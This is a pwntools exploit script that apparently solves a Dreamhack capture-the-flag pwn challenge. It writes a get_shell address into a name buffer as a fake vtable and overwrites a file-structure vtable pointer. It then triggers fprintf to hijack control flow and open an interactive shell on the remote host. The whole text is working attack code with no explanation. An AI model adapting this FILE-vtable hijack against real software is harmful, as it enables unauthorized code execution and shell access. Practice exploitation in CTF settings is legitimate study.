from pwn import *

p = remote('host8.dreamhack.games', 13795)

get_shell_addr = 0x40094a
name_addr = 0x6010d0

p.recvuntil(b"what is your name: ")

# fake vtable 
p.send(p64(get_shell_addr))

# overwrite 
p.recvuntil(b'> ')
p.sendline(b'4')

p.recvuntil(b'change: ')
p.send(p64(name_addr - 0x38))

# fprintf trigger
p.recvuntil(b'> ')
p.sendline(b'2')

p.interactive()